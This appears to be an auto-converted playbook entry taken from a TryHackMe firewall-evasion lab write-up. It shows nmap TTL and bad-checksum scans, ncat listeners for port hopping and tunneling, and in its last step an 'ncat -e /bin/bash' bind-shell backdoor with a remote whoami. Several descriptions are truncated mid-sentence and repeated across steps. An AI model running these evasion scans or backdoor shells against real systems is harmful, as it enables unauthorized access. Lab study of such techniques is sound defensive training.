---
id: challenge-firewalls-37813a
name: Firewalls
description: A firewall is software or hardware that monitors the network traffic and compares it against a set of rules before passing or blocking it. One simple analogy is a guard or gatekeeper at the entrance of an event. This gatekeeper can check the ID of individuals against a set of rules before letting them enter (or leave). Before we go into more details about firewalls, it is helpful to remember the contents of an IP packet and TCP segment. The following figure shows the fields we expect to find in an IP header. If the figure below looks complicated, you don’t need to worry as we are only interest
category: forensics
triggers: [firewalls, network_forensics, unknown]
tools: [nmap, netcat, socat, wireshark]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-b8a5c98a058c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Firewalls

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-b8a5c98a058c.json` (`TECH-080F907653616273`)
**Source validation:** `imported`

## When to use

- Firewalls
- network_forensics
- Unknown

## Steps

### 1. Evasion via Modifying Header Fields

Nmap allows you to control various header fields that might help evade the firewall. You can: Set IP time-to-live Send packets with specified IP options Send packets with a wrong TCP/UDP checksum Set TTL Nmap gives you further control over the different fields in the IP header. One of the fields you can control is the Time-to-Live (TTL). Nmap options include --ttl VALUE to set the TTL to a custom value. This option might be useful if you think the default TTL exposes your port scan activities. I Documented artifact: Pentester Terminal pentester@TryHackMe# nmap -sS -Pn --badsum -F {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2022-01-28 16:07 EET Nmap scan report for {target_ip} Host is up. All 100 scanned ports on MACHINE_IP are filtered Nmap done: 1 IP address (1 host up) scanned in 21.31 seconds

**Expected:** ┌──(kali㉿kali)-[~] └─$ sudo nmap -sS -Pn --ttl 2 -F {target_ip} Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-10 22:21 EDT Nmap scan report for {target_ip} Host is up (0.20s latency). Not shown: 97 filtered tcp ports (no-response) PORT STATE SERVICE 22/tcp open ssh 80/tcp open http 3389/tcp open ms-wbt-server Nmap done: 1 IP address (1 host up) scanned in 5.06 seconds

### 2. Evasion via Modifying Header Fields (command 2)

Nmap allows you to control various header fields that might help evade the firewall. You can: Set IP time-to-live Send packets with specified IP options Send packets with a wrong TCP/UDP checksum Set TTL Nmap gives you further control over the different fields in the IP header. One of the fields you can control is the Time-to-Live (TTL). Nmap options include --ttl VALUE to set the TTL to a custom value. This option might be useful if you think the default TTL exposes your port scan activities. I Documented artifact: ┌──(kali㉿kali)-[~] └─$ sudo nmap -sS -Pn --badsum -F {target_ip} Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-10 22:24 EDT Nmap scan report for {target_ip} Host is up. All 100 scanned ports on {target_ip} are in ignored states. Not shown: 100 filtered tcp ports (no-response) Nmap done: 1 IP address (1 host up) scanned in 21.31 seconds

**Expected:** ┌──(kali㉿kali)-[~] └─$ sudo nmap -sS -Pn --ttl 2 -F {target_ip} Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-10 22:21 EDT Nmap scan report for {target_ip} Host is up (0.20s latency). Not shown: 97 filtered tcp ports (no-response) PORT STATE SERVICE 22/tcp open ssh 80/tcp open http 3389/tcp open ms-wbt-server Nmap done: 1 IP address (1 host up) scanned in 5.06 seconds

### 3. Evasion Using Port Hopping

Three common firewall evasion techniques are: Port hopping Port tunneling Use of non-standard ports Port hopping is a technique where an application hops from one port to another till it can establish and maintain a connection. In other words, the application might try different ports till it can successfully establish a connection. Some “legitimate” applications use this technique to evade firewalls. In the following figure, the client kept trying different ports to reach the server till it dis Documented artifact: Pentester Terminal pentester@TryHackMe$ ncat -lvnp 1025 Ncat: Version 7.91 ( https://nmap.org/ncat ) Ncat: Listening on :::1025 Ncat: Listening on 0.0.0.0:1025

**Expected:** shown in the terminal output below.

### 4. Evasion Using Port Hopping (command 2)

Three common firewall evasion techniques are: Port hopping Port tunneling Use of non-standard ports Port hopping is a technique where an application hops from one port to another till it can establish and maintain a connection. In other words, the application might try different ports till it can successfully establish a connection. Some “legitimate” applications use this technique to evade firewalls. In the following figure, the client kept trying different ports to reach the server till it dis Documented artifact: Pentester Terminal pentester@TryHackMe$ ncat -lvnp 1025 Ncat: Version 7.91 ( https://nmap.org/ncat ) Ncat: Listening on :::1025 Ncat: Listening on 0.0.0.0:1025 Ncat: Connection from {target_ip}. Ncat: Connection from {target_ip}:51292.

**Expected:** shown in the terminal output below.

### 5. Evasion Using Port Hopping (command 3)

Three common firewall evasion techniques are: Port hopping Port tunneling Use of non-standard ports Port hopping is a technique where an application hops from one port to another till it can establish and maintain a connection. In other words, the application might try different ports till it can successfully establish a connection. Some “legitimate” applications use this technique to evade firewalls. In the following figure, the client kept trying different ports to reach the server till it dis Documented artifact: ┌──(kali㉿kali)-[~] └─$ nc -nvlp 21 listening on [any] 21 ... connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 53434

**Expected:** shown in the terminal output below.

### 6. Evasion Using Port Tunneling

Port tunneling is also known as port forwarding and port mapping. In simple terms, this technique forwards the packets sent to one destination port to another destination port. For instance, packets sent to port 80 on one system are forwarded to port 8080 on another system. Port Tunneling Using ncat Consider the case where you have a server behind the firewall that you cannot access from the outside. However, you discovered that the firewall does not block specific port(s). You can use this know Documented artifact: root@ip-10-10-15-106:~# nc {target_ip} 8008 GET / Welcome to Our Local Server <REDACTED_FLAG>

### 7. Evasion Using Non-Standard Ports

ncat -lvnp PORT_NUMBER -e /bin/bash will create a backdoor via the specified port number that lets you interact with the Bash shell. e or --exec executes the given command /bin/bash location of the command we want to execute On the AttackBox, we can run ncat {target_ip} PORT_NUMBER to connect to the target machine and interact with its shell. Considering the case that we have a firewall, it is not enough to use ncat to create a backdoor unless we can connect to the listening port number. Moreov

**Expected:** root@ip-10-10-237-131:~# ncat {target_ip} 8081 whoami thmredteam

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
